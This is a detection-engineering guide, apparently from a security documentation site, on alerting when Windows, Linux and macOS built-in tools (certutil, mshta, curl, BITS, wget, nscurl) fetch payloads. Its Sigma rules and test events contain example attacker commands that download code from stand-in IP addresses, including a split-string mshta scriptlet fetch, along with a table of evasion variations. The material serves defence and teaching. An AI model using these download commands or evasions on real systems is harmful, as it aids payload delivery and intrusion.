# LOLBin downloads

> Catch curl, mshta, certutil and BITS fetching payloads on Windows, and curl and wget on Linux and macOS.

Source: https://detection.studio/docs/deeper/lolbin-downloads

> [!TIP] Page summary
> - Alert when `certutil.exe`, `mshta.exe`, `curl.exe`, `regsvr32.exe` or `rundll32.exe` opens a connection to an address outside your own ranges (Sysmon event 3).
> - For BITS, alert on BITS-Client event 3 from programs outside an allowlist, as [BITS jobs](https://detection.studio/docs/deeper/bits-jobs) sets out, instead of on `bitsadmin.exe`, because the download runs inside the BITS service whichever client asked for it.
> - Keep the command-line rules as a cheap first layer, and exclude your own scripts by parent path in a [filter file](https://detection.studio/docs/filtering).
> - On Linux, alert on `curl` or `wget` with a raw public IP or a `/dev/shm` path. On macOS, alert when `curl` saves to `/tmp` or `/Users/Shared`.

## Logs to collect

| Log | Written when | Setting |
| --- | --- | --- |
| [Windows process creation](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon#event-id-1-process-creation) | A new process starts, logged as Sysmon event 1, Security event 4688 or both | [Sysmon](https://detection.studio/docs/sources/windows-endpoint) event 1, an EDR sensor, or Security 4688 with [command lines on](https://detection.studio/docs/sources/windows#audit-policy) |
| [Windows network connections](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon#event-id-3-network-connection) | Sysmon event 3: a process makes or receives a TCP or UDP connection that the configuration includes | [Sysmon](https://detection.studio/docs/sources/windows-endpoint) event 3, which is off by default, or an EDR sensor |
| [Linux process creation](https://detection.studio/docs/sources/linux-macos#linux-process-creation) | A process calls `execve` or `execveat` successfully and starts running another program | Sysmon for Linux event 1, auditd `execve` rules, or an EDR sensor |
| [macOS process creation](https://detection.studio/docs/sources/linux-macos#macos-process-creation) | A Mac process starts a program through `execve` or `posix_spawn` while a sensor subscribes to Endpoint Security exec events | An EDR sensor that reads Apple's Endpoint Security events |

## Windows LOLBins

### Downloads without a browser

A download can escape your alerts for new executables if the operator uses a program that already ships with Windows. To find the second-stage download in network events, first work out which process made the connection.

Both `certutil` and `curl` connect directly, while `mshta` fetches and runs an HTA in one go. With `bitsadmin` or PowerShell's `Start-BitsTransfer`, you'll see a different process. Those commands queue a job that the BITS service runs from `svchost.exe`.

| Typical command | Process that connects | Best evidence |
| --- | --- | --- |
| `certutil -urlcache -f http://203.0.113.9/a.exe a.exe` | `certutil.exe` | Sysmon 3, plus the [windash](https://detection.studio/docs/deeper/windash) command-line rule |
| `curl -o a.dll http://203.0.113.9/a.dll` | `curl.exe` | Sysmon 3 |
| `mshta http://203.0.113.9/x.hta` | `mshta.exe` | Sysmon 3 |
| `bitsadmin /transfer j http://203.0.113.9/a.exe C:\Users\Public\a.exe` | `svchost.exe` (BITS) | BITS-Client event 16403 with `RemoteName` |
| `Start-BitsTransfer -Source http://203.0.113.9/a.exe` | `svchost.exe` (BITS) | BITS-Client event 16403 |

The operator writes the command line. Every rule you write on it is a rule they can study and step around. However they write it, the download still opens a connection from the LOLBin or the BITS service.

### Common rule failures

The usual first rule looks for a URL on the command line. The version below follows SigmaHQ's rules for [bitsadmin](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_bitsadmin_download.yml) and [mshta](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_mshta_http.yml), folded into one and extended to `curl`.

```sigma live exercise focus="11-14"
title: LOLBin downloads from a URL
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    Image|endswith:
      - '\curl.exe'
      - '\mshta.exe'
      - '\bitsadmin.exe'
  selection_url:
    CommandLine|contains:
      - 'http://'
      - 'https://'
  condition: all of selection_*
level: medium
```
```json events
[
  {"_expect": true, "_note": "An operator downloads a DLL with curl", "Image": "C:\\Windows\\System32\\curl.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "curl.exe -o C:\\Users\\Public\\a.dll http://203.0.113.9/a.dll"},
  {"_expect": true, "_note": "An operator runs a remote HTA", "Image": "C:\\Windows\\System32\\mshta.exe", "ParentImage": "C:\\Windows\\explorer.exe", "CommandLine": "mshta.exe http://203.0.113.9/x.hta"},
  {"_expect": true, "_note": "curl reads its URL from a config file, so none appears on the command line", "Image": "C:\\Windows\\System32\\curl.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "curl.exe -K C:\\Users\\Public\\c.txt"},
  {"_expect": true, "_note": "mshta runs inline JavaScript that builds the URL from two strings", "Image": "C:\\Windows\\System32\\mshta.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "mshta.exe javascript:a=GetObject(\"script:ht\"+\"tp://203.0.113.9/x.sct\").Exec();close();"},
  {"_expect": false, "_note": "A user checks the curl version", "Image": "C:\\Windows\\System32\\curl.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "curl.exe --version"}
]
```

The config file and the split string both get through. An operator can produce endless variations of either. Before reading on, try to think of one field, outside the command line, that both of the missed downloads must produce.

### How to fix it

> [!SUCCESS]- Show the answer
> Both missed downloads still connect to `203.0.113.9`, and Sysmon event 3 records that connection with the `Image` that made it. The fixed rule watches the connections instead of the arguments, which is the idea behind SigmaHQ's [Uncommon Network Connection Initiated By Certutil.EXE](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/network_connection/net_connection_win_certutil_initiated_connection.yml), widened to the other download-capable LOLBins and limited to addresses outside the private ranges.
>
> The filter excludes `curl.exe` connections only when the parent is your monitoring agent, by full path. Here the agent checks a public status page every five minutes. The last event is an operator who runs `curl.exe` from a shell, and it still fires.

```sigma live focus="7-23"
title: LOLBin connects to an external address
id: 5a9d1e37-2c4b-4f8a-96e0-7b3c8d1f2e46
logsource:
  product: windows
  category: network_connection
detection:
  selection:
    Image|endswith:
      - '\certutil.exe'
      - '\curl.exe'
      - '\mshta.exe'
      - '\regsvr32.exe'
      - '\rundll32.exe'
    Initiated: 'true'
  filter_main_internal:
    DestinationIp|cidr:
      - '10.0.0.0/8'
      - '172.16.0.0/12'
      - '192.168.0.0/16'
      - '127.0.0.0/8'
  condition: selection and not filter_main_internal
level: high
```
```json events
[
  {"_expect": true, "_note": "curl downloads a DLL from an external server", "Image": "C:\\Windows\\System32\\curl.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "Initiated": "true", "DestinationIp": "203.0.113.9", "DestinationPort": 80},
  {"_expect": true, "_note": "curl reads its URL from a config file and still connects out", "Image": "C:\\Windows\\System32\\curl.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "Initiated": "true", "DestinationIp": "203.0.113.9", "DestinationPort": 443},
  {"_expect": true, "_note": "mshta fetches a scriptlet built from split strings", "Image": "C:\\Windows\\System32\\mshta.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "Initiated": "true", "DestinationIp": "203.0.113.9", "DestinationPort": 80},
  {"_expect": true, "_note": "certutil downloads with en dash switches that a plain command-line rule misses", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "Initiated": "true", "DestinationIp": "198.51.100.23", "DestinationPort": 443},
  {"_expect": false, "_note": "certutil fetches a revocation list from the internal certificate authority", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\System32\\svchost.exe", "Initiated": "true", "DestinationIp": "10.20.1.15", "DestinationPort": 80},
  {"_expect": false, "_note": "The Contoso monitoring agent checks a public status page", "Image": "C:\\Windows\\System32\\curl.exe", "ParentImage": "C:\\Program Files\\Contoso\\Monitor\\agent.exe", "Initiated": "true", "DestinationIp": "192.0.2.80", "DestinationPort": 443},
  {"_expect": true, "_note": "An operator runs curl from a shell to the same status page host", "Image": "C:\\Windows\\System32\\curl.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "Initiated": "true", "DestinationIp": "192.0.2.80", "DestinationPort": 443}
]
```
```yaml filter focus="8-10"
title: Contoso monitoring agent uses curl
logsource:
  product: windows
  category: network_connection
filter:
  rules:
    - 5a9d1e37-2c4b-4f8a-96e0-7b3c8d1f2e46 # LOLBin connects to an external address
  selection:
    Image|endswith: '\curl.exe'
    ParentImage: 'C:\Program Files\Contoso\Monitor\agent.exe'
  condition: not selection
```

The filter only works where your pipeline enriches connections with the parent from event 1, because Sysmon's network events do not carry `ParentImage`. Defender for Endpoint adds `InitiatingProcessParentFileName` in `DeviceNetworkEvents`, but that column holds the file name without its path, so any parent called `agent.exe` passes there. Without a parent field, exclude by the destination address instead and accept that an operator who finds the status page can reuse it.

### Red team variations

| Variation | Effect | What still catches it |
| --- | --- | --- |
| Pass the URL through a curl config file, an environment variable or split strings | Command-line rules miss it | The connection rule |
| Copy `certutil.exe` to `C:\Users\Public\cu.exe` | An `endswith` match on `Image` misses it in both rules | Add `OriginalFileName` to the process rule, and see [renamed binaries](https://detection.studio/docs/deeper/renamed) |
| Use BITS through PowerShell instead of `bitsadmin` | The download comes from `svchost.exe` | BITS-Client event 16403, as in [BITS Transfer Job Download From Direct IP](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/builtin/bits_client/win_bits_client_new_transfer_via_ip_address.yml) |
| Fetch from an internal file share the operator already controls | The private-range filter hides it | Lateral movement rules, and SMB from workstations to workstations |
| Use a domain fronted through a CDN | The connection looks like any HTTPS to a CDN | Only the process name, so the rule still fires, but analysts must not dismiss CDN addresses |

The renamed copy is the variation to fix first. It is the cheapest move for the operator, and it breaks both rules at once. Sysmon event 3 carries only the `Image` path, and `OriginalFileName` for the process is on event 1, so a join on `ProcessGuid` between the two is the version that survives a rename, if your SIEM can run it cheaply.

### Severity

Run the connection rule at high once you have a baseline for `rundll32.exe`, which some legitimate software uses to reach the internet. On a workstation, `mshta.exe` or `certutil.exe` reaching an external address deserves a look each time. `curl.exe` is noisier because developers use it, so on their machines split it into its own rule at medium and leave the others at high.

## Linux downloads

On a Linux server, alerting on external connections from `curl` and `wget` would pick up routine package installs throughout the day. Check where the download came from and where the file went. A bare public IP or a destination such as `/dev/shm` can distinguish an intruder's download from a build script's. That directory is held in memory and empties on reboot.

```sigma live focus="7-20"
title: curl or wget fetches from a raw IP or into shared memory
id: 91e4c7b0-3a5f-4d1e-b682-0f7d5a2c8e63
logsource:
  product: linux
  category: process_creation
detection:
  selection_img:
    Image|endswith:
      - '/curl'
      - '/wget'
  selection_ip:
    CommandLine|re: '(://| )[0-9]{1,3}[.][0-9]{1,3}[.][0-9]{1,3}[.][0-9]{1,3}([:/ ]|$)'
  filter_private:
    CommandLine|re: '(://| )(10[.]|127[.]|169[.]254[.]|192[.]168[.]|172[.](1[6-9]|2[0-9]|3[01])[.])'
  selection_shm:
    CommandLine|contains: '/dev/shm/'
  condition: selection_img and ((selection_ip and not filter_private) or selection_shm)
level: high
```
```json events
[
  {"_expect": true, "_note": "An attacker fetches a miner from a raw IP address", "Image": "/usr/bin/wget", "ParentImage": "/usr/bin/bash", "CommandLine": "wget -q -O /var/tmp/.k http://203.0.113.9/k", "User": "www-data"},
  {"_expect": true, "_note": "An attacker leaves out http:// because curl adds it", "Image": "/usr/bin/curl", "ParentImage": "/usr/bin/sh", "CommandLine": "curl -s 203.0.113.9/x -o /tmp/x", "User": "www-data"},
  {"_expect": true, "_note": "An attacker writes a payload into shared memory", "Image": "/usr/bin/curl", "ParentImage": "/usr/bin/dash", "CommandLine": "curl -s https://cdn.example.com/a -o /dev/shm/a", "User": "root"},
  {"_expect": false, "_note": "A cloud agent reads the metadata service", "Image": "/usr/bin/curl", "ParentImage": "/usr/bin/bash", "CommandLine": "curl -s http://169.254.169.254/latest/meta-data/instance-id", "User": "root"},
  {"_expect": false, "_note": "A health check polls Elasticsearch", "Image": "/usr/bin/curl", "ParentImage": "/usr/bin/bash", "CommandLine": "curl -s http://10.0.4.12:9200/_cluster/health", "User": "monitor"},
  {"_expect": false, "_note": "A build script installs a repository key", "Image": "/usr/bin/curl", "ParentImage": "/usr/bin/bash", "CommandLine": "curl -fsSL https://download.example.com/linux/gpg -o /etc/apt/keyrings/example.asc", "User": "root"},
  {"_expect": false, "_note": "Contoso servers fetch an exporter from the public mirror", "Image": "/usr/bin/wget", "ParentImage": "/usr/bin/bash", "CommandLine": "wget -q http://192.0.2.80/repo/node_exporter.tar.gz", "User": "root"}
]
```
```yaml filter focus="8-9"
title: Contoso package mirror
logsource:
  product: linux
  category: process_creation
filter:
  rules:
    - 91e4c7b0-3a5f-4d1e-b682-0f7d5a2c8e63 # curl or wget fetches from a raw IP or into shared memory
  selection:
    CommandLine: 'wget -q http://192.0.2.80/repo/node_exporter.tar.gz'
  condition: not selection
```

An attacker who has read the rule can add a second, private URL to the same command and trip `filter_private`. They can also skip both tools, because bash opens a connection itself through `/dev/tcp`, as on the [reverse shells](https://detection.studio/docs/deeper/reverse-shells) page. Put an egress block on servers with no reason to reach the internet, and alert on every hit. Calls to `169.254.169.254` have [their own page](https://detection.studio/docs/deeper/metadata-credentials).

## macOS downloads

On a Mac, `curl` also keeps Gatekeeper from checking the payload, because it doesn't set the `com.apple.quarantine` attribute on the file. Safari and Chrome do set it. [Unit 42](https://unit42.paloaltonetworks.com/gatekeeper-bypass-macos/) lists Shlayer, Bundlore and CoinTicker among the malware that uses `curl` for that reason. Apple's own `nscurl` downloads files as well.

```sigma live focus="6-20"
title: curl or nscurl writes to a shared folder on macOS
logsource:
  product: macos
  category: process_creation
detection:
  selection_img:
    Image|endswith:
      - '/curl'
      - '/nscurl'
  selection_out:
    CommandLine|contains:
      - ' -o '
      - ' --output '
      - ' -dl '
  selection_path:
    CommandLine|contains:
      - '/tmp/'
      - '/Users/Shared/'
  condition: all of selection_*
level: medium
```
```json events
[
  {"_expect": true, "_note": "A stealer's loader saves its disk image", "Image": "/usr/bin/curl", "ParentImage": "/bin/zsh", "CommandLine": "curl -fsSL https://updates.example.com/u.dmg -o /tmp/k2f9.dmg", "User": "jdoe"},
  {"_expect": true, "_note": "An attacker downloads with Apple's nscurl", "Image": "/usr/bin/nscurl", "ParentImage": "/bin/bash", "CommandLine": "nscurl -k https://updates.example.com/agent -o /Users/Shared/agent", "User": "jdoe"},
  {"_expect": false, "_note": "Homebrew downloads into its own cache", "Image": "/usr/bin/curl", "ParentImage": "/bin/bash", "CommandLine": "curl --location --output /Users/jdoe/Library/Caches/Homebrew/downloads/jq.tar.gz https://ghcr.io/v2/homebrew/core/jq", "User": "jdoe"},
  {"_expect": false, "_note": "A developer tests an API", "Image": "/usr/bin/curl", "ParentImage": "/bin/zsh", "CommandLine": "curl https://api.example.com/health", "User": "jdoe"}
]
```

Expect hits from vendor install scripts that stage a package in `/tmp`. Filter those by exact command line, and pair the rule with the [ClickFix](https://detection.studio/docs/deeper/clickfix#macos-terminal-pastes) one, which catches a script that is piped into a shell and saves nothing.

## Hunting tips

Your web proxy sees LOLBin downloads too. The user agent gives the tool away. BITS jobs send `Microsoft BITS/` and a version, and `certutil` sends `CertUtil URL Agent`, which SigmaHQ matches in [Bitsadmin to Uncommon IP Server Address](https://github.com/SigmaHQ/sigma/blob/master/rules/web/proxy_generic/proxy_ua_bitsadmin_susp_ip.yml) and [Suspicious User Agent](https://github.com/SigmaHQ/sigma/blob/master/rules/web/proxy_generic/proxy_ua_susp.yml). The string comes from the binary's code, so a renamed `certutil.exe` should still send it. That makes the proxy rule a cheap backstop for the rename row above. The BITS rule only fires when the host ends in a digit, a crude but quiet way to find raw IP addresses.

When the command-line rule fires on `certutil -urlcache`, collect the tool's own cache. Deleting the output file leaves it in place. Each download gets a file under `AppData\LocalLow\Microsoft\CryptnetUrlCache\Content` and an entry under `MetaData` with the source URL, in each user's profile and in the system profile. Velociraptor's [`Windows.Forensics.CertUtil`](https://github.com/Velocidex/velociraptor/blob/master/artifacts/definitions/Windows/Forensics/CertUtil.yaml) artifact parses the metadata and ships an allowlist of OCSP and certificate hosts. MITRE's CAR-2021-05-007 adds that `-verifyctl` can write its download to the same `Content` folder under a hash name. Your `certutil` command-line rule should list `verifyctl` next to `urlcache`.

## Testing with Atomic Red Team

The first [Atomic Red Team test](https://detection.studio/docs/detection-as-code/deployment#run-one-atomic-by-hand) downloads a DLL from GitHub with `curl.exe`, and the second fetches a text file with `certutil.exe`. The network connection rule should alert on both. Without Sysmon event 3 or an equivalent, neither one shows up.

```powershell
$guid = '2b080b99-0deb-4d51-af0f-833d37c4ca6a',
         'dd3b61dd-7bbc-48cd-ab51-49ad1a776df0'
Invoke-AtomicTest T1105 -TestGuids $guid
Invoke-AtomicTest T1105 -TestGuids $guid -Cleanup
```

## Recordings in Labs

| Atomic Red Team test | Rules matched |
| --- | --- |
| [certutil download (urlcache)](https://detection.studio/labs/replay?test=T1105-7) | 4, up to high |
| [Curl Download File](https://detection.studio/labs/replay?test=T1105-18) | 4, up to high |
| [Windows - BITSAdmin BITS Download](https://detection.studio/labs/replay?test=T1105-9) | 6, up to high |

## Sigma rules on GitHub

| Rule | Repository | Covers |
| --- | --- | --- |
| [Suspicious File Downloaded From Direct IP Via Certutil.EXE](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_certutil_download_direct_ip.yml) | SigmaHQ/sigma | `certutil` download switches with a raw IP address in the URL |
| [Suspicious File Download From IP Via Curl.EXE](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_curl_download_direct_ip_susp_extensions.yml) | SigmaHQ/sigma | `curl` fetching scripts or binaries by extension from a raw IP address |
| [Suspicious File Downloaded From File-Sharing Website Via Certutil.EXE](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_certutil_download_file_sharing_domains.yml) | SigmaHQ/sigma | `certutil` pulling from paste and file-sharing domains |
| [Bitsadmin to Uncommon IP Server Address](https://github.com/SigmaHQ/sigma/blob/master/rules/web/proxy_generic/proxy_ua_bitsadmin_susp_ip.yml) | SigmaHQ/sigma | Proxy logs, the BITS user agent going to a raw IP address |
| [Suspicious User Agent](https://github.com/SigmaHQ/sigma/blob/master/rules/web/proxy_generic/proxy_ua_susp.yml) | SigmaHQ/sigma | Proxy logs, a list of tool user agents that includes `CertUtil URL Agent` |
| [Remote File Download Via Desktopimgdownldr Utility](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_desktopimgdownldr_remote_file_download.yml) | SigmaHQ/sigma | A lesser-known LOLBin that downloads through the lock screen image setting |
| [CertUtil Downloading Malicious Binaries](https://github.com/mbabinski/Sigma-Rules/blob/main/2024_RedCanary_ThreatDetectionReport/technique_ingress_tools_transfer_certutil_download.yml) | mbabinski/Sigma-Rules | Red Canary's `urlcache` plus `split` pattern, experimental and set to low |
| [Suspicious Download and Execute Pattern via Curl/Wget](https://github.com/SigmaHQ/sigma/blob/master/rules/linux/process_creation/proc_creation_lnx_curl_wget_exec_tmp.yml) | SigmaHQ/sigma | A `sh -c` line that calls `curl` or `wget` with a path in `/tmp` or `/dev/shm` |
| [Download File To Potentially Suspicious Directory Via Wget](https://github.com/SigmaHQ/sigma/blob/master/rules/linux/process_creation/proc_creation_lnx_wget_download_suspicious_directory.yml) | SigmaHQ/sigma | `wget -O` into `/tmp`, at medium |
| [File Download Via Nscurl - MacOS](https://github.com/SigmaHQ/sigma/blob/master/rules/macos/process_creation/proc_creation_macos_nscurl_usage.yml) | SigmaHQ/sigma | Any `nscurl` download on a Mac, at medium |

## References

- [SigmaHQ: Uncommon Network Connection Initiated By Certutil.EXE](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/network_connection/net_connection_win_certutil_initiated_connection.yml)
- [SigmaHQ: File Download Via Bitsadmin](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_bitsadmin_download.yml)
- [SigmaHQ: Remotely Hosted HTA File Executed Via Mshta.EXE](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_mshta_http.yml)
- [SigmaHQ: BITS Transfer Job Download From Direct IP](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/builtin/bits_client/win_bits_client_new_transfer_via_ip_address.yml)
- [LOLBAS: Living Off The Land Binaries and Scripts](https://lolbas-project.github.io/)
- [ATT&CK T1105: Ingress Tool Transfer](https://attack.mitre.org/techniques/T1105/)
- [Red Canary: Ingress Tool Transfer](https://redcanary.com/threat-detection-report/techniques/ingress-tool-transfer/)
- [MITRE CAR: CertUtil Download With VerifyCtl and Split Arguments](https://github.com/mitre-attack/car/blob/master/analytics/CAR-2021-05-007.yaml)
- [Velociraptor: Windows.Forensics.CertUtil artifact](https://github.com/Velocidex/velociraptor/blob/master/artifacts/definitions/Windows/Forensics/CertUtil.yaml)
- [Unit 42: Gatekeeper bypass, uncovering weaknesses in a macOS security mechanism](https://unit42.paloaltonetworks.com/gatekeeper-bypass-macos/)
- [Elastic: Payload downloaded by curl or wget and piped to an interpreter](https://github.com/elastic/detection-rules/blob/main/rules/linux/execution_payload_downloaded_by_curl_wget_and_piped_to_interpreter.toml)
